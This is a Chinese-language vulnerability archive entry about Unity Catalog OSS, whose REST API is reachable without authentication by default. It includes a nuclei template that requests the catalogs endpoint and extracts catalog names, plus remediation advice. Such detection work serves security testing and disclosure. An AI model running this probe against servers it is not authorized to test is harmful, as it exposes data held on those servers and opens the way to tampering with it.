---
title: 'unity-catalog-unauth: Unity Catalog - Unauthenticated API Access'
cve: ''
severity: 高危
type: ''
vendor: unitycatalog
product: unity_catalog
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unity-catalog-unauth.yaml
biupoc_url: https://poc.biu.life/ti/WNe7VdhHjRVPg-ne73tZVOlrhg4R2QaDfPOSKkT1FdEBYjLTYV7p3PFsoUYjzxgxKr6CHaRVuo5cTe0mGMvAM8GOXHdUbMsjuUSvlHo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unity-catalog-unauth.yaml
---

# unity-catalog-unauth: Unity Catalog - Unauthenticated API Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WNe7VdhHjRVPg-ne73tZVOlrhg4R2QaDfPOSKkT1FdEBYjLTYV7p3PFsoUYjzxgxKr6CHaRVuo5cTe0mGMvAM8GOXHdUbMsjuUSvlHo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：unity_catalog
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Unity Catalog OSS ships with server.authorization set to disable by default. In this mode the server does not register its authentication decorators, so the Unity Catalog REST API is reachable without a token. An unauthenticated GET /api/2.1/unity-catalog/catalogs returns the catalog listing, and the same access allows reading and changing schemas, tables, volumes, functions and models.

## PoC

```yaml
id: unity-catalog-unauth

info:
  name: Unity Catalog - Unauthenticated API Access
  author: s4e-io
  severity: high
  description: |
    Unity Catalog OSS ships with server.authorization set to disable by default. In this mode the server does not register its authentication decorators, so the Unity Catalog REST API is reachable without a token. An unauthenticated GET /api/2.1/unity-catalog/catalogs returns the catalog listing, and the same access allows reading and changing schemas, tables, volumes, functions and models.
  remediation: |
    Set server.authorization=enable in etc/conf/server.properties, configure the identity provider settings, and restrict network access to the Unity Catalog server.
  reference:
    - https://docs.unitycatalog.io/server/auth/
    - https://github.com/unitycatalog/unitycatalog/blob/v0.7.0/etc/conf/server.properties
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N
    cvss-score: 8.2
    cwe-id: CWE-306
  metadata:
    verified: true
    vendor: unitycatalog
    product: unity_catalog
  tags: unity-catalog,exposure,misconfig,unauth

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/2.1/unity-catalog/catalogs"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"catalogs":'
          - '"next_page_token":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200

    extractors:
      - type: json
        part: body
        json:
          - '.catalogs[].name'
# digest: 4b0a00483046022100c984dd7b4916fee110f158eecf185d332bcdce7af8ce3f64be7a955ae63344ed022100c1ffbd32db159413887c9d40c0fea49e70267917e4ffd8e2b1deb52dee41966e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_unity-catalog-unauth-unity-catalog-unauthenticated-api-access.yaml`](../../pocs/2026/2026_unity-catalog-unauth-unity-catalog-unauthenticated-api-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unity-catalog-unauth.yaml
